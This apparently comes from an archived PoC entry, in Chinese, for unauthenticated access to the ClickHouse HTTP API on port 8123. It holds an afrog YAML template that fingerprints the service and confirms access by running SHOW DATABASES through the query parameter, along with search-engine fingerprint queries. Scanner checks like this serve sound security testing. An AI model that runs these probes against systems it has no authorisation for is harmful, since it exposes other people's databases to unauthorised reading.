---
title: 'clickhouse-api-unauth: ClickHouse API 数据库接口未授权访问漏洞 8123端口'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ClickHouse API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/clickhouse-api-unauth.yaml
biupoc_url: https://poc.biu.life/ti/041EHRGkQ5K9pP5GWSlYxkVlexbBxXJsH8zHJIZvVlf0ADs8ARfu17b82CWedw7USViWxp1Lu8SB7AUnJquXRRDtjj4LK1vXe_E6BuIEPitjJ3bPkbkWQupSQQukVmBc6mKnySMVzpxjUVg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/database/ClickHouse-API-%E6%95%B0%E6%8D%AE%E5%BA%93%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2021-899594
- https://github.com/Threekiii/Awesome-POC/blob/master/%E6%95%B0%E6%8D%AE%E5%BA%93%E6%BC%8F%E6%B4%9E/ClickHouse%20API%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/455452.html
- https://github.com/FeiNiao/ClickHouse-database-unauthorized
- http://cn-sec.com/archives/tag/clickhouse%E6%95%B0%E6%8D%AE%E5%BA%938123%E7%AB%AF%E5%8F%A3%E7%9A%84%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE
- https://github.com/hktalent/MyDocs/blob/main/ClickHouse%208123%E7%AB%AF%E5%8F%A3.md
- https://www.ddosi.org/afrog/
---

# clickhouse-api-unauth: ClickHouse API 数据库接口未授权访问漏洞 8123端口

> 数据来源：[BiuPoC](https://poc.biu.life/ti/041EHRGkQ5K9pP5GWSlYxkVlexbBxXJsH8zHJIZvVlf0ADs8ARfu17b82CWedw7USViWxp1Lu8SB7AUnJquXRRDtjj4LK1vXe_E6BuIEPitjJ3bPkbkWQupSQQukVmBc6mKnySMVzpxjUVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ClickHouse API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ClickHouse API 数据库接口存在未授权访问漏洞，攻击者通过漏洞可以执行任意SQL命令获取数据库数据ClickHouse 8123端口"ClickHouse" && body="ok"protocol="ClickHouse" && port="8123"

## PoC

```yaml
id: clickhouse-api-unauth

info:
  name: ClickHouse API 数据库接口未授权访问漏洞 8123端口
  author: zan8in
  severity: high
  verified: false
  description: |-
    ClickHouse API 数据库接口存在未授权访问漏洞，攻击者通过漏洞可以执行任意SQL命令获取数据库数据
    ClickHouse 8123端口
    "ClickHouse" && body="ok"
    protocol="ClickHouse" && port="8123"
  reference:
    - http://wiki.peiqi.tech/wiki/serverapp/ClickHouse/ClickHouse%20API%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
    - http://wiki.peiqi.tech/redteam/vulnerability/unauthorized/ClickHouse%208123%E7%AB%AF%E5%8F%A3.html
  tags: clickhouse,api,unauth
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /
    expression: response.status == 200 && response.body.bcontains(b'Ok.') && response.raw_header.bcontains(b'X-ClickHouse-Summary:')
  r1:
    request:
      method: GET
      path: /?query=SHOW%20DATABASES
    expression: response.status == 200 && response.body.bcontains(b'db_ananas') && response.body.bcontains(b'db_portrait') && response.body.bcontains(b'default') && response.body.bcontains(b'system')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_clickhouse-api-unauth-clickhouse-api-数据库接口未授权访问漏洞-8123端口.yaml`](../../pocs/2025/2025_clickhouse-api-unauth-clickhouse-api-数据库接口未授权访问漏洞-8123端口.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/clickhouse-api-unauth.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/database/ClickHouse-API-%E6%95%B0%E6%8D%AE%E5%BA%93%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2021-899594
- https://github.com/Threekiii/Awesome-POC/blob/master/%E6%95%B0%E6%8D%AE%E5%BA%93%E6%BC%8F%E6%B4%9E/ClickHouse%20API%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/455452.html
- https://github.com/FeiNiao/ClickHouse-database-unauthorized
- http://cn-sec.com/archives/tag/clickhouse%E6%95%B0%E6%8D%AE%E5%BA%938123%E7%AB%AF%E5%8F%A3%E7%9A%84%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE
- https://github.com/hktalent/MyDocs/blob/main/ClickHouse%208123%E7%AB%AF%E5%8F%A3.md
- https://www.ddosi.org/afrog/
